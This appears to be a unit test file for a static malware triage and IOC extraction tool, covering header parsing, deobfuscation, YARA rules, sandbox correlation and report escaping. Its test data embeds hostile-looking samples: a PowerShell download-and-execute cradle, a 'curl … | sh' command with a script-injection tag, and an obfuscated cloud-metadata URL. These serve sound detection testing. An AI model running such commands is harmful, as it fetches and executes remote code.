"""Comprehensive unit & integration tests for the merged Malware Triage & IOC Generator."""

from __future__ import annotations

import base64
import hashlib
import json
import shutil
import struct
import sys
import tempfile
import unittest
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parent.parent
BACKEND_DIR = PROJECT_ROOT / "backend"
for p in (str(PROJECT_ROOT), str(BACKEND_DIR)):
    if p not in sys.path:
        sys.path.insert(0, p)

from fastapi.testclient import TestClient  # noqa: E402

import main as backend_main  # noqa: E402
import triage as cli_triage  # noqa: E402
from analyzer.binary_inspector import inspect_binary_headers  # noqa: E402
from analyzer.deep_inspector import (  # noqa: E402
    compute_entropy_profile,
    detect_crypto_and_compilers,
    disassemble_entry_point,
    inspect_non_binary_artifact,
    synthesize_yara_rule,
)
from analyzer.file_detector import identify_magic, safe_read_artifact, shannon_entropy, sliding_window_entropy  # noqa: E402
from analyzer.hashing import compute_file_hashes  # noqa: E402
from analyzer.ioc_extractor import (  # noqa: E402
    build_ioc_manifest,
    build_stix_bundle,
    validate_manifest_schema,
    write_ioc_manifest_files,
)
from analyzer.models import (  # noqa: E402
    CapabilityMatch,
    FileMetadata,
    HashDigest,
    HeaderInspection,
    IoCEntry,
    RiskAssessment,
    ScoreFactor,
    TriageResult,
    YaraMatch,
)
from analyzer.report_generator import render_html_report, render_markdown_report  # noqa: E402
from analyzer.sandbox_correlator import correlate_with_sandbox, find_sandbox_report  # noqa: E402
from analyzer.strings_extractor import defang_ioc, extract_iocs, extract_strings  # noqa: E402
from analyzer.yara_scanner import YaraScanner, benchmark_yara_rules, validate_rule_source  # noqa: E402
from samples.generate_samples import build_synthetic_pe  # noqa: E402


class TestCoreSafetyAndHashing(unittest.TestCase):
    def test_entropy_and_magic_detection(self) -> None:
        self.assertEqual(shannon_entropy(b""), 0.0)
        self.assertEqual(shannon_entropy(b"\x00" * 1024), 0.0)
        high = shannon_entropy(bytes(range(256)) * 4)
        self.assertAlmostEqual(high, 8.0, places=3)
        max_win, high_cnt = sliding_window_entropy(b"\x00" * 1024 + bytes(range(256)) * 4)
        self.assertGreaterEqual(max_win, 7.9)
        self.assertGreaterEqual(high_cnt, 1)

        self.assertEqual(identify_magic(b"\x7fELF\x02\x01\x01\x00")[0], "ELF")
        mz = bytearray(0x90)
        mz[0:2] = b"MZ"
        mz[0x3C:0x40] = (0x80).to_bytes(4, "little")
        mz[0x80:0x84] = b"PE\x00\x00"
        self.assertEqual(identify_magic(bytes(mz))[0], "PE")
        self.assertEqual(identify_magic(b"%PDF-1.7\n")[0], "PDF")
        self.assertEqual(identify_magic(b"#!/bin/bash\necho hi\n")[0], "Script/Shell")

    def test_safe_read_and_hashing(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            sample = Path(td) / "payload.bin"
            payload = b"static-triage-test-payload-123456" * 150
            sample.write_bytes(payload)

            meta, data = safe_read_artifact(sample, max_analysis_bytes=1024)
            self.assertEqual(meta.size_bytes, len(payload))
            self.assertTrue(meta.truncated_for_analysis)
            self.assertEqual(len(data), 1024)

            digests = compute_file_hashes(sample, imphash="abcd1234", rich_header_sha256="deadbeef")
            self.assertEqual(digests.md5, hashlib.md5(payload).hexdigest())
            self.assertEqual(digests.sha256, hashlib.sha256(payload).hexdigest())
            self.assertEqual(digests.imphash, "abcd1234")
            self.assertEqual(digests.rich_header_sha256, "deadbeef")


class TestBinaryInspectionAndFallbacks(unittest.TestCase):
    def test_pe_and_elf_inspection(self) -> None:
        pe_path = PROJECT_ROOT / "samples" / "suspicious" / "suspicious_pe_injector.exe"
        insp, imphash, _ = inspect_binary_headers(pe_path.read_bytes(), "PE")
        self.assertEqual(insp.format_type, "PE")
        self.assertEqual(insp.bitness, 64)
        self.assertIsNotNone(imphash)
        self.assertIn("tls_callbacks_present", insp.anomalies)
        caps = {c.capability for c in insp.capabilities}
        self.assertIn("process_injection", caps)
        self.assertIn("network_c2", caps)

        # Benign CRT IsDebuggerPresent alone must not trigger anti_debug_evasion
        benign_pe = build_synthetic_pe(
            imports={"kernel32.dll": ["IsDebuggerPresent", "QueryPerformanceCounter", "ExitProcess"]},
            strings_blob=b"Hello benign app\x00",
        )
        b_insp, _, _ = inspect_binary_headers(benign_pe, "PE")
        self.assertNotIn("anti_debug_evasion", {c.capability for c in b_insp.capabilities})

        elf_path = PROJECT_ROOT / "samples" / "suspicious" / "suspicious_elf_rootkit.elf"
        e_insp, e_imp, _ = inspect_binary_headers(elf_path.read_bytes(), "ELF")
        self.assertEqual(e_insp.format_type, "ELF")
        self.assertIsNone(e_imp)
        self.assertIn("executable_stack_pt_gnu_stack", e_insp.anomalies)
        e_caps = {c.capability for c in e_insp.capabilities}
        self.assertIn("rootkit_hooking", e_caps)
        self.assertIn("anti_debug_evasion", e_caps)

    def test_malformed_fallbacks(self) -> None:
        corrupt_pe = bytearray(0x9C)
        corrupt_pe[0:2] = b"MZ"
        struct.pack_into("<I", corrupt_pe, 0x3C, 0x80)
        corrupt_pe[0x80:0x84] = b"PE\x00\x00"
        struct.pack_into("<HHIIIHH", corrupt_pe, 0x84, 0x8664, 1, 0, 0, 0, 0xF0, 0x0022)
        pe_insp, _, _ = inspect_binary_headers(bytes(corrupt_pe), "PE")
        self.assertEqual(pe_insp.architecture, "x64")
        self.assertIn("malformed_pe_headers_fallback_used", pe_insp.anomalies)

        corrupt_elf = bytearray(52)
        corrupt_elf[0:6] = b"\x7fELF\x02\x01"
        struct.pack_into("<HH", corrupt_elf, 16, 2, 62)
        elf_insp, _, _ = inspect_binary_headers(bytes(corrupt_elf), "ELF")
        self.assertEqual(elf_insp.bitness, 64)
        self.assertIn("malformed_elf_headers_fallback_used", elf_insp.anomalies)


class TestStringsDeobfuscationAndIoCs(unittest.TestCase):
    def test_base64_xor_defanging_and_fp_filtering(self) -> None:
        cmd = "powershell -NoP -Command IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.22/x.ps1')"
        b64 = base64.b64encode(cmd.encode("utf-16le")).decode("ascii")
        xor_url = bytes(b ^ 0x3A for b in b"https://hidden-xor-c2.xyz/beacon\x00")
        blob = (
            b"http://198.51.100.10:8080/a.exe\x00kernel32.dll\x00version 1.2.3.4\x00"
            b"127.0.0.1\x00https://schemas.microsoft.com/2003/10/serialization/\x00"
            + f"cmd={b64}\x00".encode("ascii")
            + b"\x00\x00"
            + xor_url
        )
        strings, summary = extract_strings(blob, min_len=4, enable_xor_scan=True)
        self.assertGreaterEqual(summary["decoded_base64_count"], 1)
        self.assertGreaterEqual(summary["xor_decoded_count"], 1)

        iocs = extract_iocs(strings, include_benign_infra=False)
        ips = {i.value for i in iocs if i.ioc_type == "ipv4"}
        doms = {i.value for i in iocs if i.ioc_type == "domain"}
        self.assertIn("198.51.100.10", ips)
        self.assertIn("198.51.100.22", ips)
        self.assertNotIn("1.2.3.4", ips)
        self.assertNotIn("127.0.0.1", ips)
        self.assertIn("hidden-xor-c2.xyz", doms)
        self.assertNotIn("kernel32.dll", doms)
        self.assertNotIn("schemas.microsoft.com", doms)
        self.assertEqual(defang_ioc("email", "ops@bad-domain.xyz"), "ops[@]bad-domain[.]xyz")
        self.assertEqual(defang_ioc("ipv6", "2001:db8::1"), "2001[:]db8[:][:]1")

    def test_advanced_deobfuscation_disassembly_crypto_and_documents(self) -> None:
        import io
        import zipfile
        import zlib

        # 1. Hex, CharCode, Backtick, and Base64+Zlib decoding
        z_payload = base64.b64encode(zlib.compress(b"http://169.254.169.254/latest/meta-data/")).decode("ascii")
        obf_blob = (
            b"\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f\\x63\\x32\\x2d\\x68\\x65\\x78\\x2e\\x6f\\x6e\\x69\\x6f\\x6e\\x2f\\x67\x00"
            b"String.fromCharCode(104,116,116,112,58,47,47,99,50,45,99,104,114,46,120,121,122)\x00"
            b"I`n`v`o`k`e`-`E`x`p`r`e`s`s`i`o`n\x00"
            + z_payload.encode("ascii")
        )
        strings, summary = extract_strings(obf_blob, min_len=4, enable_xor_scan=False)
        encs = {s.encoding for s in strings}
        self.assertIn("hex-decoded", encs)
        self.assertIn("charcode-decoded", encs)
        self.assertIn("backtick-decoded", encs)
        self.assertIn("base64-zlib-decoded", encs)
        iocs = extract_iocs(strings)
        self.assertTrue(any(i.value == "169.254.169.254" and "cloud_metadata" in i.tags for i in iocs))
        self.assertTrue(any("tor_hidden_service" in i.tags for i in iocs))

        # 2. Capstone entry-point disassembly + entropy profile + synthesized YARA rule
        pe_path = PROJECT_ROOT / "samples" / "suspicious" / "suspicious_pe_injector.exe"
        pe_bytes = pe_path.read_bytes()
        insp, imphash, _ = inspect_binary_headers(pe_bytes, "PE")
        disasm = disassemble_entry_point(pe_bytes, insp)
        self.assertTrue(disasm["available"])
        self.assertGreater(disasm["instruction_count"], 0)
        prof = compute_entropy_profile(pe_bytes, bins=16)
        self.assertGreater(len(prof), 4)

        rule_src = synthesize_yara_rule(pe_path.name, "PE", "a" * 64, imphash, iocs, strings)
        ok, _ = validate_rule_source(rule_src)
        self.assertTrue(ok)

        # 3. Crypto constants detection (AES S-Box + SHA256)
        crypto_blob = bytes.fromhex("637c777bf26b6fc53001672bfed7ab76") + struct.pack("<4I", 0x6A09E667, 0xBB67AE85, 0x3C6EF372, 0xA54FF53A)
        cc = detect_crypto_and_compilers(crypto_blob, HeaderInspection("OTHER"))
        algos = {h["algorithm"] for h in cc["crypto_constants"]}
        self.assertIn("AES S-Box", algos)
        self.assertIn("SHA-256 Constants (LE)", algos)

        # 4. Archive / PDF static inspection
        zbuf = io.BytesIO()
        with zipfile.ZipFile(zbuf, "w") as zf:
            zf.writestr("word/vbaProject.bin", b"dummy macro bytes")
            zf.writestr("payload.pdf.exe", b"MZ...")
        nb_zip = inspect_non_binary_artifact(zbuf.getvalue(), "ZIP", "doc.zip")
        self.assertTrue(nb_zip["has_vba_macros"])
        self.assertIn("ooxml_vba_macro_present", nb_zip["anomalies"])

        pdf_bytes = b"%PDF-1.7\n1 0 obj\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> /URI (http://198.51.100.9/a) >>\nendobj"
        nb_pdf = inspect_non_binary_artifact(pdf_bytes, "PDF", "test.pdf")
        self.assertIn("pdf_embedded_javascript", nb_pdf["anomalies"])
        self.assertIn("pdf_automatic_action_trigger", nb_pdf["anomalies"])


class TestYaraAndSandboxAndReports(unittest.TestCase):
    def test_yara_tuned_zero_fp_and_fallback(self) -> None:
        rules_dir = BACKEND_DIR / "yara_rules"
        pos = sorted((PROJECT_ROOT / "samples" / "suspicious").glob("*"))
        neg = sorted((PROJECT_ROOT / "samples" / "benign").glob("*"))
        metrics = benchmark_yara_rules(rules_dir, pos, neg, include_legacy=False)
        self.assertEqual(metrics["true_positives"], len(pos))
        self.assertEqual(metrics["false_positives"], 0)
        self.assertEqual(metrics["precision"], 1.0)
        self.assertEqual(metrics["recall"], 1.0)

        # Verify legacy rules also compile cleanly without syntax errors
        legacy_scanner = YaraScanner(rules_dir, include_legacy=True)
        self.assertGreater(len(legacy_scanner.loaded_files), 4)

        # Verify pure-Python fallback engine
        with tempfile.TemporaryDirectory() as td:
            rf = Path(td) / "fb.yar"
            rf.write_text(
                """
rule FB_Test {
    meta:
        severity = "high"
    strings:
        $mz = { 4D 5A ?? ?? 50 45 }
        $u = "http://198.51.100.7" ascii
    condition:
        uint16(0) == 0x5A4D and $mz and $u and filesize < 1MB
}
""",
                encoding="utf-8",
            )
            fb = YaraScanner(rf, prefer_libyara=False)
            hits = fb.scan_bytes(b"MZ\x90\x00PE\x00\x00 http://198.51.100.7/gate", filename="t.exe")
            self.assertEqual(len(hits), 1)
            self.assertEqual(hits[0].engine, "pure-python-fallback")

    def test_sandbox_correlator_and_cuckoo_adapter(self) -> None:
        sb_dir = PROJECT_ROOT / "sandbox_data"
        pe_path = PROJECT_ROOT / "samples" / "suspicious" / "suspicious_pe_ransom_evader.exe"
        sha = hashlib.sha256(pe_path.read_bytes()).hexdigest()
        found = find_sandbox_report(sha, pe_path.name, sandbox_dir=sb_dir)
        self.assertIsNotNone(found)
        static_iocs = [IoCEntry("domain", "dormant.xyz", "dormant[.]xyz", 0.72, "static_string")]
        corr, _ = correlate_with_sandbox(found[0], found[1], static_iocs, HeaderInspection("PE"), [])
        self.assertTrue(corr.evasion_detected)
        self.assertEqual(corr.sandbox_engine, "CAPE-Sandbox")
        self.assertEqual(len(corr.static_only_iocs), 1)

    def test_manifest_stix_and_xss_escaping(self) -> None:
        xss_ioc = IoCEntry(
            "suspicious_command",
            "curl http://198.51.100.1/x.sh | sh <script>alert(1)</script>",
            "curl hxxp://198[.]51[.]100[.]1/x.sh | sh <script>alert(1)</script>",
            0.9,
            "static_string",
            severity="high",
        )
        res = TriageResult(
            analyzed_at="2026-12-02T00:00:00Z",
            file_metadata=FileMetadata(
                filename="<img src=x>.exe",
                filepath="<img src=x>.exe",
                resolved_path="<img src=x>.exe",
                size_bytes=512,
                file_type="PE",
                magic_description="PE32+",
                magic_hex="4D 5A",
                overall_entropy=6.1,
                max_window_entropy=6.5,
                high_entropy_windows=0,
            ),
            hashes=HashDigest("0" * 32, "1" * 40, "a" * 64, "2" * 128),
            header_inspection=HeaderInspection("PE", architecture="x64", bitness=64),
            string_summary={"total_ascii": 5},
            extracted_strings=[],
            iocs=[xss_ioc],
            yara_matches=[YaraMatch(rule="TestRule", namespace="test")],
            sandbox_correlation=None,
            risk_assessment=RiskAssessment(75, "high", "malicious", ["T1059"], [ScoreFactor("test", "Pipe | test", 10, "a | b")]),
        )
        manifest = build_ioc_manifest([res])
        validate_manifest_schema(manifest.to_dict())
        stix = build_stix_bundle(manifest)
        self.assertEqual(stix["type"], "bundle")
        types = {o["type"] for o in stix["objects"]}
        self.assertTrue({"identity", "malware", "indicator", "relationship"}.issubset(types))

        with tempfile.TemporaryDirectory() as td:
            paths = write_ioc_manifest_files(manifest, td)
            self.assertTrue(paths["json"].exists() and paths["stix"].exists() and paths["csv"].exists())

        md = render_markdown_report([res], manifest)
        self.assertIn("\\|", md)
        html_doc = render_html_report([res], manifest)
        self.assertNotIn("<script>alert(1)</script>", html_doc)
        self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt;", html_doc)


class TestCLIAndWebAPI(unittest.TestCase):
    def test_cli_end_to_end_and_gate(self) -> None:
        self.assertEqual(cli_triage.main(["validate-rules"]), 0)
        with tempfile.TemporaryDirectory() as td:
            code = cli_triage.main([
                "scan",
                "-t", str(PROJECT_ROOT / "samples"),
                "--sandbox-dir", str(PROJECT_ROOT / "sandbox_data"),
                "-o", td,
                "--fail-on-severity", "critical",
                "--quiet",
            ])
            self.assertEqual(code, 2)
            m = json.loads((Path(td) / "ioc_manifest.json").read_text(encoding="utf-8"))
            validate_manifest_schema(m)
            self.assertEqual(m["total_samples_analyzed"], 7)
            self.assertGreaterEqual(m["summary_by_validation"].get("confirmed", 0), 5)

            benign_out = Path(td) / "benign"
            b_code = cli_triage.main([
                "scan",
                "-t", str(PROJECT_ROOT / "samples" / "benign"),
                "-o", str(benign_out),
                "--fail-on-severity", "low",
                "--quiet",
            ])
            self.assertEqual(b_code, 0)

    def test_fastapi_endpoints_single_batch_exports_yara(self) -> None:
        client = TestClient(backend_main.app)

        # Health & catalog
        r_health = client.get("/api/health")
        self.assertEqual(r_health.status_code, 200)
        self.assertEqual(r_health.json()["version"], "2.1.0")

        r_rules = client.get("/api/yara/rules")
        self.assertEqual(r_rules.status_code, 200)
        self.assertGreater(r_rules.json()["total_rules"], 10)

        r_bench = client.post("/api/yara/benchmark", json={"include_legacy": False})
        self.assertEqual(r_bench.status_code, 200)
        self.assertEqual(r_bench.json()["false_positive_rate"], 0.0)
        self.assertEqual(r_bench.json()["recall"], 1.0)

        # Single upload + explicit sandbox JSON
        pe_bytes = (PROJECT_ROOT / "samples" / "suspicious" / "suspicious_pe_injector.exe").read_bytes()
        sb_bytes = (PROJECT_ROOT / "sandbox_data" / "suspicious_pe_injector.json").read_bytes()
        r_up = client.post(
            "/api/analyze",
            files=[
                ("files", ("suspicious_pe_injector.exe", pe_bytes, "application/octet-stream")),
                ("sandbox_file", ("suspicious_pe_injector.json", sb_bytes, "application/json")),
            ],
            data={"enable_yara": "true", "enable_xor_scan": "true"},
        )
        self.assertEqual(r_up.status_code, 200)
        job_id = r_up.json()["job_id"]

        r_job = client.get(f"/api/jobs/{job_id}")
        self.assertEqual(r_job.status_code, 200)
        job = r_job.json()
        self.assertEqual(job["status"], "completed")
        self.assertGreaterEqual(job["result"]["risk_score"], 75)
        self.assertIsNotNone(job["result"]["sandbox_correlation"])
        self.assertGreaterEqual(job["result"]["yara"]["matches_count"], 2)
        self.assertTrue(job["result"]["pe"]["pe_indicators"]["packed_or_encrypted"])
        self.assertTrue(job["result"]["disassembly"]["available"])
        self.assertGreater(len(job["result"]["entropy_profile"]), 0)
        self.assertIn("execution_injection", job["result"]["attack_surface_vectors"])
        self.assertIn("rule Candidate_", job["result"]["generated_yara_rule"])

        r_dash = client.get("/api/dashboard")
        self.assertEqual(r_dash.status_code, 200)
        self.assertGreaterEqual(r_dash.json()["metrics"]["total_cases"], 1)

        # Verify all export formats
        for fmt in ("json", "stix", "csv", "markdown", "html", "triage"):
            r_exp = client.get(f"/api/jobs/{job_id}/export/{fmt}")
            self.assertEqual(r_exp.status_code, 200, f"Export failed for {fmt}")
            self.assertGreater(len(r_exp.content), 20)

        # Verify STIX bundle validity & manifest schema
        manifest_dl = client.get(f"/api/jobs/{job_id}/export/json").json()
        validate_manifest_schema(manifest_dl)
        stix_dl = client.get(f"/api/jobs/{job_id}/export/stix").json()
        self.assertEqual(stix_dl["type"], "bundle")

        # Cleanup job
        r_del = client.delete(f"/api/jobs/{job_id}")
        self.assertEqual(r_del.status_code, 200)

        # Verify homepage, samples list, legacy single 'file=' param, and custom YARA lifecycle
        r_home = client.get("/")
        self.assertEqual(r_home.status_code, 200)
        self.assertIn("Skandavel", r_home.text)

        r_samples = client.get("/api/samples")
        self.assertEqual(r_samples.status_code, 200)
        self.assertEqual(len(r_samples.json()["samples"]), 7)

        r_legacy = client.post(
            "/api/analyze?enable_yara=true&include_legacy_rules=true",
            files={"file": ("suspicious_pe_injector.exe", pe_bytes, "application/octet-stream")},
        )
        self.assertEqual(r_legacy.status_code, 200)
        leg_id = r_legacy.json()["job_id"]
        leg_job = client.get(f"/api/jobs/{leg_id}").json()
        self.assertEqual(leg_job["status"], "completed")
        client.delete(f"/api/jobs/{leg_id}")

        r_val = client.post("/api/yara/validate", json={"source": 'rule UnitTmp { strings: $a = "abc" condition: $a }'})
        self.assertTrue(r_val.json()["valid"])

        r_save = client.post(
            "/api/yara/rules",
            json={"filename": "__unit_tmp_rule.yar", "content": 'rule UnitTmpSaved { strings: $a = "xyz" condition: $a }'},
        )
        self.assertEqual(r_save.status_code, 200)
        r_del_rule = client.delete("/api/yara/rules/__unit_tmp_rule.yar")
        self.assertEqual(r_del_rule.status_code, 200)

        # Batch sample corpus run
        r_corp = client.post("/api/analyze/samples", json={"sample_names": [], "auto_match_sandbox": True})
        self.assertEqual(r_corp.status_code, 200)
        corp_id = r_corp.json()["job_id"]
        corp_job = client.get(f"/api/jobs/{corp_id}").json()
        self.assertEqual(corp_job["status"], "completed")
        self.assertEqual(corp_job["result"]["batch_summary"]["total_samples"], 7)
        self.assertEqual(corp_job["result"]["batch_summary"]["sandbox_matched_count"], 3)
        client.delete(f"/api/jobs/{corp_id}")


if __name__ == "__main__":
    unittest.main(verbosity=2)
